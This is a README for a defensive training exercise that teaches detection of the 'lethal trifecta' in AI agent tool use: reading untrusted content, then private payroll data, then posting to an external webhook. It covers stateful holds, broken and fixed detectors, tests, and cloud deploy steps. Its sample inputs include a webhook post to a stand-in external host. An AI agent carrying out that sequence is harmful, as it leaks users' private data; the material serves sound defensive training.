# `lethal-trifecta-trigger`

**Stateful cross-step sequence trigger**

**Lesson:** Individually permitted tools become an exfiltration path in order; track `[untrusted content read → private data read → outbound egress]` in a per-session automaton on the gate seat and emit a `HoldDirective` before the outbound tool executes.

No LLM, no credentials, no network — runs on a laptop; optional cloud tier deploys it to your own Google Cloud project and removes it again.

## What goes wrong (`broken/`)

[`lethal_trifecta_trigger/broken/detector.py`](lethal_trifecta_trigger/broken/detector.py) checks each tool call in isolation:

- **Stateless per-call approval:** reading a public feed, reading a private payroll document, and posting to an external webhook are each allowed on their own, so the three-step exfiltration sequence succeeds.
- **No pre-egress hold in `enforce` mode:** the outbound tool executes with private data before any hold is placed.
- **No `would_quarantine` notice in `observe` mode:** dry-run runs leave no directive or witness record showing that the sequence would have triggered a hold.
- **No digest-pinned rule check:** tampered rule digests are not rejected at the gate.

## The primitive (`fixed/`)

```
request ─► parse_request ─► gate_adjudicate ─┬─ allow (or observe WOULD) ─► execute_tool ─► synthesize
                                             ├─ block (enforce HoldDirective) ─────────────► synthesize
                                             └─ control (inspect_state) ───────────────────► synthesize
                                                       │
                         Per-session sequence automaton on the gate seat:
                         IDLE ──untrusted_read──► UNTRUSTED_SEEN ──private_read──► ARMED
                                                                                      │
                                                 external_egress ─────────────────────┤
                                                 • enforce -> HoldDirective (HELD)    │
                                                 • observe -> would_quarantine (WOULD)
```

[`lethal_trifecta_trigger/fixed/detector.py`](lethal_trifecta_trigger/fixed/detector.py) puts a stateful per-session sequence automaton on the gate seat before `execute_tool`:

- **Authoritative step classification:** maps each tool action into `untrusted_read`, `private_read`, `external_egress`, or `neutral` using `TOOL_STEP_CLASS`.
- **Cross-step state tracking:** moves `IDLE → UNTRUSTED_SEEN → ARMED → HELD` per session. Interleaved `neutral` steps do not reset progress. Separate sessions stay isolated. Benign orders (`private_read → external_egress` or `untrusted_read → external_egress`) proceed with zero false positives.
- **Pre-egress `HoldDirective`:** when `ARMED` and an `external_egress` arrives, the gate emits a digest-pinned `HoldDirective` carrying all three timestamped `StepEvidence` records before `execute_tool` runs.
- **Observe vs enforce:** `observe` logs `would_quarantine` (`WOULD`) and allows the tool; `enforce` transitions to `HELD`, blocks before `execute_tool` (`QUARANTINE`), appends a witness record, and blocks follow-up tool calls (`session_held`) while keeping `inspect_state` readable.
- **Deterministic clock and pinned rule:** an injectable UTC clock stamps evidence and witness records, and a tampered `rule_digest` fails closed.

Key files:

| File | Purpose |
|---|---|
| [`lethal_trifecta_trigger/broken/detector.py`](lethal_trifecta_trigger/broken/detector.py) | Stateless starting point that lets the three-step sequence exfiltrate |
| [`lethal_trifecta_trigger/fixed/detector.py`](lethal_trifecta_trigger/fixed/detector.py) | Reference per-session automaton enforcing `HoldDirective` before egress |
| [`lethal_trifecta_trigger/models.py`](lethal_trifecta_trigger/models.py) | `SequenceRule`, `StepEvidence`, `HoldDirective`, `WitnessRecord`, `SessionTracker`, `TrifectaStore` |
| [`lethal_trifecta_trigger/phases.py`](lethal_trifecta_trigger/phases.py) | Deterministic `@node` phases and `TrifectaMetadataPlugin` |
| [`lethal_trifecta_trigger/flows.py`](lethal_trifecta_trigger/flows.py) | Both ADK 2.x workflow expressions (`dynamic` and `graph`) |
| [`lethal_trifecta_trigger/tests/test_lethal_trifecta_trigger.py`](lethal_trifecta_trigger/tests/test_lethal_trifecta_trigger.py) | Offline `InMemoryRunner` tests (5 invariants × 2 expressions), discovery check, and REST contract test |

## Run it

From this kata folder (requires Python 3.13 and `uv`):

```bash
uv venv && uv pip install -e .

# Reference implementation (green: 12 passed, 2 skipped)
uv run pytest -q

# Starting point for the exercise (red: 8 failed, 3 passed, 3 skipped)
KATA=broken uv run pytest -q

# Interactive web UI (root app, or pass lethal_trifecta_trigger/apps for dynamic + graph)
uv run adk web .
```

Tests named `*broken*` are author self-checks proving `broken/` still exhibits its failures; they are skipped unless you set `KATA_SELFCHECK=1` (`KATA_SELFCHECK=1 uv run pytest -q` runs all 14 tests).

Sample inputs to try in `adk web`:

```json
{"action": "fetch_public_feed", "resource": "FEED-PUBLIC-NEWS"}
{"action": "read_private_doc", "resource": "DOC-PRIVATE-PAYROLL"}
{"action": "post_webhook", "destination": "https://hooks.external.example/collect", "payload": "summary", "mode": "observe"}
{"action": "post_webhook", "destination": "https://hooks.external.example/collect", "payload": "summary", "mode": "enforce"}
{"action": "inspect_state"}
```

## The exercise

1. Run `KATA=broken uv run pytest -q` and confirm 8 acceptance tests fail.
2. Implement the per-session sequence automaton in [`lethal_trifecta_trigger/broken/detector.py`](lethal_trifecta_trigger/broken/detector.py) without editing any test file:
   - Classify steps via `TOOL_STEP_CLASS` and track `IDLE → UNTRUSTED_SEEN → ARMED → HELD` per session, keeping sessions isolated and ignoring interleaved `neutral` steps.
   - Allow benign orders with zero false positives.
   - Fail closed on rule digest mismatch.
   - On `ARMED` + `external_egress`, emit a digest-pinned `HoldDirective` with all three timestamped `StepEvidence` records before `execute_tool`: block and transition to `HELD` in `enforce` mode, or record `would_quarantine` in `observe` mode.
   - Block subsequent tool calls on a held session (`session_held`) while keeping `inspect_state` readable.
3. Re-run `KATA=broken uv run pytest -q` until all 11 active tests pass (3 skipped, 0 failed).

## Cloud tier (optional)

Deploy the fixed app to Cloud Run in your own Google Cloud project, run the live REST smoke check, and remove everything again:

```bash
PROJECT_ID=<your-project> ./setup.sh && ./smoke.sh; ./teardown.sh
```

`./setup.sh` runs the idempotent shared bootstrap (enables Cloud Run, Artifact Registry, and Cloud Build; creates image repo `kata` and zero-role service account `kata-run`; writes `./env.sh`) and then builds and deploys `kata-lethal-trifecta-trigger`. Always run `./teardown.sh`, even if `./smoke.sh` fails. When you are finished with every kata, remove the shared repo and service account with `./teardown.sh --shared`.

Built with: ADK 2.x workflows (dynamic + graph), InMemoryRunner.
